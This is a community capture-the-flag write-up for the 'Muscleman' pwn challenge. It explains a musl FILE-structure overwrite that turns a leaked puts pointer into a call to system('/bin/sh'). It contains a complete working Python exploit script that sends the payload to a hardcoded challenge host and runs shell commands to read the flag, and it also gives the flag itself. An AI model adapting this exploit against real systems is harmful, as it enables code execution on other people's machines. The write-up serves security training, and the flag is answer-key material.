# Writeup — Muscleman (Pwn, 100 pts)

> **Source:** [krauq — BackdoorCTF 2026](https://ctf.krauq.com/backdoorctf-2026) (community writeup).
> Text and code are the author's; only paths and local-run notes were adapted to this archive.

- **Challenge:** Pwn / Muscleman — 100 pts, 475 solves · [`../description.md`](../description.md)
- **Handout:** [`../files/`](../files) (1 file)
- **Local instance:** `nc 127.0.0.1 6028` — original endpoint is offline; see [`../recreate/`](../recreate)
- **Run it:** `cd "Pwn/Muscleman/recreate/server/public" && socat -T600 TCP-LISTEN:6028,reuseaddr,fork EXEC:"./chall"`
- **Note:** the scripts below still point at the original host (`136.71.x.x`); swap in `127.0.0.1` + the local port above to run them against the recreation.

---

## Description

A small musl-based service leaks one pointer and then reads user data into a FILE object.

## Solution

The greeting leaked `puts`. Subtracting the bundled musl offset gave the libc base. The 254-byte input overwrote the FILE structure: `wpos` is made different from `wbase`, the `write` callback becomes `system`, and the lock field is disabled. The buffer starts with `/bin/sh`, so closing or flushing the FILE calls `system("/bin/sh")`. The shell read the challenge flag.

**Process**

1. Read the bundled ELF and musl library. The program prints `puts` with `%p`, accepts up to 254 input bytes, then copies 256 bytes onto the musl `stderr` FILE object.
2. Subtract musl's `puts` offset `0x570cd` from the printed pointer. Add `system`'s offset `0x4955a` to obtain the callback target for this same library.
3. Build the 254-byte overwrite so the FILE buffer begins with `/bin/sh`, `wpos` differs from `wbase`, the write callback points to `system`, and the lock cannot block the call.
4. Send the payload and let the exit/flush path call the overwritten callback. The resulting shell reads the flag file.

Uses the allocator and FILE-structure overwrite to redirect execution in the supplied musl service.

```python
#!/usr/bin/env python3
"""Exploit the supplied musl FILE overwrite against the organizer endpoint."""

import re
import socket
import struct
import sys
import time


HOST = "136.71.32.116"
PORT = 6028
PUTS_OFFSET = 0x570CD
SYSTEM_OFFSET = 0x4955A


def p64(value):
    return struct.pack("<Q", value)


def recv_leak(sock):
    data = b""
    sock.settimeout(5)
    while len(data) < 1024:
        try:
            chunk = sock.recv(1024)
        except socket.timeout:
            break
        if not chunk:
            break
        data += chunk
        if b"0x" in data:
            sock.settimeout(0.2)  # Wait for the rest of a fragmented pointer.
    match = re.search(rb"0x[0-9a-fA-F]+", data)
    if not match:
        raise RuntimeError(f"No libc pointer in greeting: {data!r}")
    return int(match.group(), 16), data


def main():
    with socket.create_connection((HOST, PORT), timeout=5) as sock:
        puts, greeting = recv_leak(sock)
        libc = puts - PUTS_OFFSET
        if libc & 0xFFF:
            raise RuntimeError(f"Unexpected libc base: {libc:#x}")
        print(f"greeting={greeting!r}", file=sys.stderr)
        print(f"puts={puts:#x} libc={libc:#x}", file=sys.stderr)

        payload = bytearray(254)  # fgets(..., 0xff) accepts at most 254 bytes.
        payload[:8] = b"/bin/sh\0"
        payload[0x28:0x30] = p64(1)  # wpos != wbase -> close_file calls write
        payload[0x48:0x50] = p64(libc + SYSTEM_OFFSET)  # FILE.write
        payload[0x8C:0x90] = struct.pack("<I", 0xFFFFFFFF)  # no FILE lock
        sock.sendall(payload)
        time.sleep(0.2)
        sock.sendall(b"pwd; ls -la; cat /flag* ./flag* 2>/dev/null; exit\n")

        sock.settimeout(3)
        while True:
            try:
                chunk = sock.recv(4096)
            except socket.timeout:
                break
            if not chunk:
                break
            sys.stdout.buffer.write(chunk)
            sys.stdout.buffer.flush()


if __name__ == "__main__":
    main()
```

**Flag:** `flag{evenintheeraofdoomfsopisjustsoso..}`
